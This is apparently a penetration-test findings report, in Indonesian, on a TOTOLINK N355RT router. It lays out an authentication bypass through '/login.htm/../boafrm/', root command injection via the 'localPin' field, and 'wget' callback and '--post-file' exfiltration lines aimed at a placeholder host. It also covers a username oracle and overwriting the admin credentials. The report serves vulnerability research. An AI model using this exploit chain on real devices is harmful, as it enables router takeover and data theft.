# Temuan & Bukti Pengujian

Catatan ini merangkum hasil pengujian pada perangkat nyata (2026-12-31) sebagai referensi teknis. **Tidak ada kredensial asli, hash, atau data sensitif perangkat yang dicantumkan di sini.**

## Target

| Item | Nilai |
|---|---|
| Alamat saat pengujian | `<IP-uji>` (HTTP port 80) |
| Fingerprint halaman | `<title>TOTOLINK</title>`, login page dengan API JSON `topicurl` |
| `Server` header | `Boa/0.94.14rc21` |
| Firmware (`/etc/version`) | `TOTOLINK-N355RT-Ad-V1.0.0-B20230804.1835` |
| OS / BusyBox | Linux MIPS, BusyBox `v1.13.4` (2023-08-09) |
| Storage | rootfs squashfs (`ro`), `/var` ramfs (`rw`), webroot `/var/web` |
| Port terbuka | hanya TCP 80 (pemindaian 1-65535) |

## Recon awal

- `POST /boafrm/formLogin` dengan `{"topicurl":"getting/IsOrgUserPass"}` menghasilkan flag `isorgpass=no`, `isorgadmin=no` (kredensial default sudah diubah; username `admin` bukan username aktif).
- `GET /config.dat` -> redirect ke halaman login (tidak terekspos tanpa autentikasi).
- `POST /boafrm/formLogin` dengan kredensial uji salah:
  - username salah -> response `$('#myDiv').html(lgerr6);`
  - password salah -> response `$('#myDiv').html(lgerr8);`
  - (memberi oracle validitas username)
- Path `/syspassword.htm`-style pages dan seluruh `/boafrm/*` direct tanpa sesi -> 302 ke `login.htm`.
- Port 22/23/443/7547/8080/8443/32764/5555 tertutup.

## Auth bypass (terkonfirmasi)

| Request | Hasil |
|---|---|
| `POST /boafrm/formNoSuchHandler` (direct) | `302` -> `login.htm?t=...` |
| `POST /login.htm/../boafrm/formNoSuchHandler` (path mentah) | `404`; body: `The requested URL /login.htm/boafrm/formNoSuchHandler was not found on this server.` |
| `POST /login.htm/../boafrm/formAjaxGet` body topic fiktif | `200`, body kosong |
| `POST /login.htm/../boafrm/formWsc` payload valid | `302` -> `countDownPage.htm?t=...` |

Catatan: `GET /login.htm/../wizardset.htm` -> `400`; bypass berlaku untuk endpoint `/boafrm/*`, bukan file statis.

## Command injection (terkonfirmasi)

- Handler `formWsc` menjalankan `flash set HW_WLAN0_WSC_PIN <localPin>` via `system()` (root). Injeksi `localPin=1;<cmd>;#` mengeksekusi `<cmd>`.
- Bukti tidak langsung (callback): payload `localPin=1;wget http://<host-uji>:8000/ping;#` menghasilkan log akses HTTP dari IP router ke server uji.
- Bukti side effect: setelah injeksi, `flash get HW_WLAN0_WSC_PIN` -> `"1"` (nilai dari prefix payload).
- Handler membalas `302 countDownPage.htm`, dengan waktu proses ~5-10 detik; router sempat reload singkat.
- Buffer perintah firmware: 100 byte; prefix `flash set HW_WLAN0_WSC_PIN ` = 27 byte; payload tool maksimum realistis ~81 byte (username/password 15 karakter + lead 8 digit).

## Kredensial admin & flash

- `flash all` (perlu eksekusi root) menampilkan variabel antara lain:
  - `USER_NAME`, `USER_PASSWORD` (hash 32 hex)
  - `DEF_USER_NAME`, `DEF_USER_PASSWORD`
  - `HW_WLAN0_WSC_PIN`, `DEF_WLAN0_WSC_PSK`, dan variabel sensitif lain (PPPoE, TR-069/ACS, dll.)
- Data sensitif dari config/`flash all` sengaja tidak disalin ke repo ini.
- Perilaku `flash set USER_PASSWORD`:
  - Nilai yang diberikan adalah password efektif (plaintext).
  - `flash get USER_PASSWORD` setelahnya menampilkan 32-hex yang berbeda (bentuk hash/encoded).
  - Login dengan plaintext tersebut berhasil.
  - Catatan: saat nilai berupa string 32-hex diberikan ke `flash set`, string itulah yang menjadi password efektif; jadi selalu berikan plaintext.
- Setelah `flash set` + reload handler, kredensial baru langsung bisa dipakai login (tanpa reboot manual). Verifikasi: respons login kosong + `/home.htm` 200.
- Jika diset ke kredensial default pabrik (mis. `admin`/`admin`): `IsOrgUserPass` -> `isorgpass=yes`, `isorgadmin=yes`; halaman login menampilkan layar "New Login Password" (paksa set password awal), tetapi API `setting/setUserLogin` tetap menerima `admin`/`admin` dengan respons kosong.

## Perilaku sesi / `sessionCheck`

- Setelah satu kali login sukses dari suatu IP, request ke handler (termasuk via bypass) dari IP tersebut tanpa token -> `403` dengan pesan:
  `Your client does not have permission to change the settings.`
- Token `sessionCheck` (32 hex) tersedia di hidden input halaman terautentikasi, mis. `GET /logout.htm`:
  `<input name="sessionCheck" id="sessionCheck" type="hidden" value="...">`
- Menyertakan field `sessionCheck=<token>` pada body `formWsc` membuat request diterima (`302 countDownPage`). Token tetap berlaku setelah reload handler.
- `POST /boafrm/formLogout` (field `sessionCheck`, `return-url`) membuat `/home.htm` kembali 302, tetapi state IP login di memori Boa dapat bertahan (request handler masih 403) sampai reboot/timeout.
- Reboot router (via injeksi `localPin=1;reboot;#` saat terautentikasi) mengembalikan kondisi fresh: `/home.htm` 302 (belum login), bypass tanpa token kembali bekerja. Waktu sampai HTTP siap kembali ~22 detik pada perangkat uji.

## WPS

- Injeksi `localPin` selalu menjalankan `flash set HW_WLAN0_WSC_PIN <lead>`. Dengan lead `1`, WPS PIN menjadi tidak valid.
- Dengan memakai lead berupa 8 digit PIN (opsi `--wps-pin`), nilai PIN WPS dipulihkan sekaligus selama proses injeksi.
- Nilai PIN tidak dicantumkan di repo.

## Endpoint & handler yang diamati

- `/login.htm`: halaman login (API JSON `topicurl`).
- `/boafrm/formLogin`: `getting/IsOrgUserPass`, `setting/setLangConfig`, `setting/getSanvas`, `setting/setAdminPass`, `setting/setUserLogin`.
- `/boafrm/formPasswordSetup`: form ganti kredensial (butuh kredensial lama; field: `sessionCheck`, `Cusername`, `Cpassword`, `userName`, `newPass`, `confPass`, `submit-url`).
- `/boafrm/formLogout`: logout (butuh `sessionCheck`).
- `/boafrm/formAjaxGet` & `/boafrm/formAjaxSet`: API JSON `topicurl` untuk halaman admin.
- `/boafrm/formWsc`: handler WPS (sink command injection `localPin`).
- `/boafrm/formWlSiteSurvey`, `/boafrm/formWlanSetup`, `/boafrm/formSiteSurveyProfile`: handler lain yang ada; referensi riset keluarga ini mendokumentasikan injeksi tambahan di `formWlSiteSurvey` (`wlanif`) dan `formWlanSetup`->`formSiteSurveyProfile` (SSID).
- `/boafrm/formSysCmd`: 404 (tidak ada di firmware ini).

## Timeline eksekusi (ringkas)

1. Recon (read-only): fingerprint, port, API login, oracle username, status default.
2. Uji bypass path `/login.htm/../boafrm/...` -> terkonfirmasi.
3. Uji RCE via callback `wget` ke HTTP server lokal -> terkonfirmasi.
4. Eksfil data via staged script (`wget` + `sh`, output `wget --post-file`): `/etc/version`, `/proc/mtd`, `flash all`, halaman web, binary `boa`/`flash` untuk analisis.
5. Verifikasi perilaku `flash set USER_PASSWORD` (plaintext vs hash) dan login API.
6. Tangani 403/sessionCheck: ambil token dari `/logout.htm`; reboot untuk menguji jalur fresh.
7. Jalankan tool final dua kali:
   - Run 1 (IP sudah bersesi): membuktikan fallback `sessionCheck` end-to-end.
   - Run 2 (setelah reboot, fresh): membuktikan jalur utama tanpa sesi end-to-end; kredensial final dibuat dan diverifikasi.
8. Verifikasi akhir via `flash get`: `USER_NAME`, `USER_PASSWORD`, `DEF_USER_NAME`, `DEF_USER_PASSWORD`, `HW_WLAN0_WSC_PIN` diperbarui.
